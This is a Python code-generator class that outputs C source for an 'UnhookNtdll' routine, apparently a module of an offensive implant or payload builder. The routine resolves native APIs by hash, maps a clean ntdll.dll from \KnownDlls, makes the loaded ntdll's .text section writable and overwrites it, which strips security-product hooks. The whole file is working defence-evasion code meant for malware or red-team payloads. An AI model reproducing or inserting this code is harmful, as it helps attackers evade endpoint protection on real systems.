class UnhookNtdll:
    def __init__(self, prefix="GC"):
        self.prefix = prefix
        self.name = "unhook_ntdll"
        self.description = "ntdll Unhooking remaps clean .text from KnownDlls"

    def generate_header_declaration(self):
        return f"EXTERN_C BOOL {self.prefix}_UnhookNtdll(VOID);"

    def generate_helpers(self):
        p = self.prefix
        return f"""
typedef NTSTATUS (NTAPI *pfnNtOpenSection)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES);
typedef NTSTATUS (NTAPI *pfnNtMapViewOfSection)(HANDLE, HANDLE, PVOID*, ULONG_PTR, SIZE_T, PLARGE_INTEGER, PSIZE_T, ULONG, ULONG, ULONG);
typedef NTSTATUS (NTAPI *pfnNtUnmapViewOfSection)(HANDLE, PVOID);
typedef NTSTATUS (NTAPI *pfnNtClose)(HANDLE);

static PIMAGE_SECTION_HEADER {p}_FindSection(PVOID pBase, const char* szName) {{
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pBase;
    if (pDos->e_magic != 0x5A4D) return NULL;

    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)((PBYTE)pBase + pDos->e_lfanew);
    if (pNt->Signature != 0x4550) return NULL;

    PIMAGE_SECTION_HEADER pSec = (PIMAGE_SECTION_HEADER)((PBYTE)pNt + sizeof(IMAGE_NT_HEADERS));

    for (DWORD i = 0; i < pNt->FileHeader.NumberOfSections; i++) {{
        char cmpName[9];
        for (int j = 0; j < 8; j++) cmpName[j] = pSec[i].Name[j];
        cmpName[8] = 0;

        if (!strncmp(cmpName, szName, 8)) return &pSec[i];
    }}
    return NULL;
}}
"""

    def generate_implementation(self, hash_ntopen, hash_ntmap, hash_ntunmap, hash_ntclose):
        p = self.prefix
        return f"""
BOOL {p}_UnhookNtdll(VOID) {{
    PVOID pNtdll = {p}_GetNtdllBase();
    if (!pNtdll) return FALSE;

    pfnNtOpenSection pOpen = (pfnNtOpenSection){p}_GetProcByHash(pNtdll, 0x{hash_ntopen:08X}U);
    pfnNtMapViewOfSection pMap = (pfnNtMapViewOfSection){p}_GetProcByHash(pNtdll, 0x{hash_ntmap:08X}U);
    pfnNtUnmapViewOfSection pUnmap = (pfnNtUnmapViewOfSection){p}_GetProcByHash(pNtdll, 0x{hash_ntunmap:08X}U);
    pfnNtClose pClose = (pfnNtClose){p}_GetProcByHash(pNtdll, 0x{hash_ntclose:08X}U);

    if (!pOpen || !pMap || !pUnmap || !pClose) return FALSE;

    WCHAR szPath[] = L"\\\\KnownDlls\\\\ntdll.dll";
    UNICODE_STRING usPath;
    usPath.Buffer = szPath;
    usPath.Length = (USHORT)(lstrlenW(szPath) * 2);
    usPath.MaximumLength = usPath.Length + 2;

    OBJECT_ATTRIBUTES oa;
    oa.Length = sizeof(OBJECT_ATTRIBUTES);
    oa.RootDirectory = NULL;
    oa.ObjectName = &usPath;
    oa.Attributes = OBJ_CASE_INSENSITIVE;
    oa.SecurityDescriptor = NULL;
    oa.SecurityQualityOfService = NULL;

    HANDLE hSection = NULL;
    NTSTATUS status = pOpen(&hSection, SECTION_MAP_READ, &oa);
    if (!NT_SUCCESS(status) || !hSection) return FALSE;

    PVOID pCleanNtdll = NULL;
    SIZE_T szView = 0;
    LARGE_INTEGER liOffset;
    liOffset.QuadPart = 0;

    status = pMap(hSection, (HANDLE)-1, &pCleanNtdll, 0, 0, &liOffset, &szView, ViewUnmap, 0, PAGE_READONLY);
    if (!NT_SUCCESS(status) || !pCleanNtdll) {{
        pClose(hSection);
        return FALSE;
    }}

    PIMAGE_SECTION_HEADER pTextSec = {p}_FindSection(pNtdll, ".text");
    PIMAGE_SECTION_HEADER pCleanSec = {p}_FindSection(pCleanNtdll, ".text");

    if (!pTextSec || !pCleanSec) {{
        pUnmap((HANDLE)-1, pCleanNtdll);
        pClose(hSection);
        return FALSE;
    }}

    PVOID pTextAddr = (PBYTE)pNtdll + pTextSec->VirtualAddress;
    PVOID pCleanAddr = (PBYTE)pCleanNtdll + pCleanSec->VirtualAddress;
    SIZE_T szText = pTextSec->Misc.VirtualSize;

    DWORD oldProt = 0;
    if (!VirtualProtect(pTextAddr, szText, PAGE_EXECUTE_READWRITE, &oldProt)) {{
        pUnmap((HANDLE)-1, pCleanNtdll);
        pClose(hSection);
        return FALSE;
    }}

    CopyMemory(pTextAddr, pCleanAddr, szText);

    DWORD tmpProt = 0;
    VirtualProtect(pTextAddr, szText, oldProt, &tmpProt);

    pUnmap((HANDLE)-1, pCleanNtdll);
    pClose(hSection);

    return TRUE;
}}
"""
